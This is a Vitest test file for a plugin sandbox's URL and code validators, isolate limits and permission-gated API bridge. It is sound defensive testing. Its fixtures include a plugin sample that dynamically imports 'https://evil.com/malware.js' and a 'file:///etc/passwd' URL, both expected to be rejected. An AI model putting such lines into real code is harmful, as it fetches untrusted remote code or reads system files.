// Sandbox service tests (F021d)

import { describe, it, expect, beforeEach, vi } from "vitest";
import {
  isValidPluginUrl,
  validatePluginCode,
} from "../lib/sandbox/plugin-loader";
import { DEFAULT_ISOLATE_CONFIG } from "../lib/sandbox/types";

// Test plugin loader utilities (can test without mocking QuickJS)
describe("Plugin Loader Utilities", () => {
  describe("isValidPluginUrl", () => {
    it("should accept HTTPS URLs", () => {
      expect(isValidPluginUrl("https://example.com/plugin.js")).toBe(true);
      expect(
        isValidPluginUrl("https://cdn.example.com/plugins/my-plugin.js"),
      ).toBe(true);
    });

    it("should reject HTTP URLs in production", () => {
      const originalEnv = process.env.NODE_ENV;
      process.env.NODE_ENV = "production";
      expect(isValidPluginUrl("http://example.com/plugin.js")).toBe(false);
      process.env.NODE_ENV = originalEnv;
    });

    it("should accept HTTP URLs in development", () => {
      const originalEnv = process.env.NODE_ENV;
      process.env.NODE_ENV = "development";
      expect(isValidPluginUrl("http://localhost:3000/plugin.js")).toBe(true);
      process.env.NODE_ENV = originalEnv;
    });

    it("should reject invalid URLs", () => {
      expect(isValidPluginUrl("not-a-url")).toBe(false);
      expect(isValidPluginUrl("")).toBe(false);
      expect(isValidPluginUrl("file:///etc/passwd")).toBe(false);
      expect(isValidPluginUrl("ftp://example.com/file.js")).toBe(false);
    });
  });

  describe("validatePluginCode", () => {
    it("should accept valid plugin code", () => {
      const code = `
        const fn = () => {
          console.log('Hello');
        };
        export default fn;
      `;
      const result = validatePluginCode(code);
      expect(result.valid).toBe(true);
      expect(result.errors).toHaveLength(0);
    });

    it("should reject code with eval", () => {
      const code = `
        const fn = (code) => {
          return eval(code);
        };
        export default fn;
      `;
      const result = validatePluginCode(code);
      expect(result.valid).toBe(false);
      expect(result.errors).toContain("eval() is not allowed in plugins");
    });

    it("should reject code with Function constructor", () => {
      const code = `
        const fn = new Function('return 1 + 1');
        export default fn;
      `;
      const result = validatePluginCode(code);
      expect(result.valid).toBe(false);
      expect(result.errors).toContain("new Function is not allowed");
    });

    it("should reject code with CommonJS require", () => {
      const code = `
        const fs = require('fs');
        export default fs;
      `;
      const result = validatePluginCode(code);
      expect(result.valid).toBe(false);
      expect(result.errors).toContain(
        "CommonJS require() is not allowed, use ES imports",
      );
    });

    it("should reject code with dynamic imports from URLs", () => {
      const code = `
        const plugin = await import('https://evil.com/malware.js');
        export default plugin;
      `;
      const result = validatePluginCode(code);
      expect(result.valid).toBe(false);
      expect(result.errors).toContain(
        "Dynamic imports from URLs are not allowed",
      );
    });
  });
});

describe("Isolate Config", () => {
  it("should have default memory limit of 128MB", () => {
    expect(DEFAULT_ISOLATE_CONFIG.memoryLimitBytes).toBe(128 * 1024 * 1024);
  });

  it("should have default CPU time limit of 5 seconds", () => {
    expect(DEFAULT_ISOLATE_CONFIG.cpuTimeLimitMs).toBe(5000);
  });

  it("should have default max code size of 5MB", () => {
    expect(DEFAULT_ISOLATE_CONFIG.maxCodeSizeBytes).toBe(5 * 1024 * 1024);
  });

  it("should have default max restart attempts of 3", () => {
    expect(DEFAULT_ISOLATE_CONFIG.maxRestartAttempts).toBe(3);
  });
});

describe("Plugin API Module Code", () => {
  // Test the API bridge module generation
  it("should generate valid module code with storage permission", async () => {
    const { createPluginAPIModuleCode } =
      await import("../lib/sandbox/plugin-api-bridge");

    const code = createPluginAPIModuleCode({
      installedPluginId: "install-1",
      pluginId: "plugin-1",
      serverId: "server-1",
      permissions: ["useStorage", "readMessages"],
      storageCallbacks: {
        get: async () => null,
        set: async () => {},
        delete: async () => {},
        listKeys: async () => [],
      },
    });

    // Should include context info
    expect(code).toContain('"plugin-1"');
    expect(code).toContain('"server-1"');
    expect(code).toContain('"install-1"');

    // Should export Commune
    expect(code).toContain("export const Commune");
    expect(code).toContain("globalThis.Commune");
  });

  it("should generate module code that denies storage without permission", async () => {
    const { createPluginAPIModuleCode } =
      await import("../lib/sandbox/plugin-api-bridge");

    const code = createPluginAPIModuleCode({
      installedPluginId: "install-1",
      pluginId: "plugin-1",
      serverId: "server-1",
      permissions: ["readMessages"], // No useStorage
      storageCallbacks: {
        get: async () => null,
        set: async () => {},
        delete: async () => {},
        listKeys: async () => [],
      },
    });

    // Should include permission check that throws
    expect(code).toContain(
      "PERMISSION_DENIED: useStorage permission not granted",
    );
  });
});

// Mock-based tests for sandbox service (orchestration logic)
describe("Sandbox Service", () => {
  // These tests would require extensive mocking of QuickJS and database
  // For now, we test the publicly accessible functions that don't require QuickJS

  describe("getAllPluginSandboxes", () => {
    it("should return empty array when no sandboxes exist", async () => {
      // Reset any existing manager
      const { resetIsolateManager, getIsolateManager } =
        await import("../lib/sandbox/isolate-manager");
      resetIsolateManager();

      const manager = getIsolateManager();
      const sandboxes = manager.getAllIsolates();
      expect(sandboxes).toEqual([]);
    });
  });

  describe("getIsolateManager", () => {
    it("should return singleton manager instance", async () => {
      const { getIsolateManager } =
        await import("../lib/sandbox/isolate-manager");

      const manager1 = getIsolateManager();
      const manager2 = getIsolateManager();

      expect(manager1).toBe(manager2);
    });

    it("should apply custom config", async () => {
      const { resetIsolateManager, getIsolateManager } =
        await import("../lib/sandbox/isolate-manager");
      resetIsolateManager();

      const customConfig = {
        memoryLimitBytes: 64 * 1024 * 1024, // 64MB
        cpuTimeLimitMs: 3000, // 3s
      };

      const manager = getIsolateManager(customConfig);
      const config = manager.getConfig();

      expect(config.memoryLimitBytes).toBe(64 * 1024 * 1024);
      expect(config.cpuTimeLimitMs).toBe(3000);
    });
  });
});
